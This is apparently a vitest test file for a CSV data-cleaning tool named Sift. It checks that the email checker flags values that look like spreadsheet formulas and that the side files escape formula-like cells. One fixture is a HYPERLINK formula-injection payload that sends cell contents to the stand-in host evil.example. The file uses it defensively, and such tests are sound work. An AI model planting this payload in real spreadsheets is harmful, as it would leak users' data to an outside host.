// Spreadsheet formulas: the email fix must not sign off on one, and the side
// files Sift writes (changes.csv, flagged.csv) show such cells as text. The
// data file itself keeps its bytes, so undo stays exact.
import { afterAll, describe, expect, it } from "vitest";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import Papa from "papaparse";
import { applyFix, dryRunFix, undoFix } from "./fix";
import { email } from "./formats";
import { loadRules } from "./rules";

const rules = loadRules(fileURLToPath(new URL("../../rules.contacts.json", import.meta.url)));
const dir = mkdtempSync(join(tmpdir(), "sift-formula-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));

const HYPERLINK = '=HYPERLINK("http://evil.example/?x="&A1;"click")@x.com';
const csv = (rows: string[][]) => Papa.unparse([["lead_id", "email"], ...rows], { newline: "\n" }) + "\n";
const parse = (f: string) => Papa.parse<string[]>(readFileSync(f, "utf8").trim()).data;

describe("the email checker and formulas", () => {
  it("flags an address that is really a formula, never fixes it", () => {
    for (const v of [HYPERLINK, "+carol@example.com", "-x@example.com", "@x@example.com", 'a"b@example.com']) {
      const r = email.check(v);
      expect(r.status, v).toBe("flag");
    }
    expect(email.check(HYPERLINK)).toMatchObject({ reason: "it looks like a spreadsheet formula" });
    expect(email.check("carol+news@example.com").status).toBe("standard");
  });
});

describe("side files show formula-like cells as text", () => {
  const file = join(dir, "leads.csv");
  const rows = [["=1+1", " Bob@Example.com"], ["@L2", HYPERLINK], ["L3", "+carol@example.com"]];
  for (let i = 4; i <= 12; i++) rows.push([`L${i}`, `p${i}@example.com`]);
  const original = csv(rows);
  writeFileSync(file, original);

  it("flagged.csv and changes.csv escape them, the data file does not", () => {
    const d = dryRunFix(file, "email", rules, { flaggedFile: true, outputDir: dir });
    expect(d.wouldChange).toBe(1);
    const flagged = parse(d.flaggedPath!);
    expect(flagged.map((r) => r[1])).toEqual(["record_id", "'@L2", "L3"]);

    const a = applyFix(file, "email", rules, { dryRunId: d.dryRunId, outputDir: dir });
    if (a.status !== "applied") throw new Error("expected the fix to apply");
    const changes = parse(a.changesPath);
    expect(changes[1]).toEqual(["'=1+1", "email", " Bob@Example.com", "bob@example.com", "1"]);

    // The output keeps every other byte: the id is still =1+1 there.
    expect(readFileSync(a.outputPath, "utf8")).toBe(original.replace("\" Bob@Example.com\"", "bob@example.com"));
    const u = undoFix(a.receiptPath);
    expect(readFileSync(u.restoredPath, "utf8")).toBe(original);
  });
});
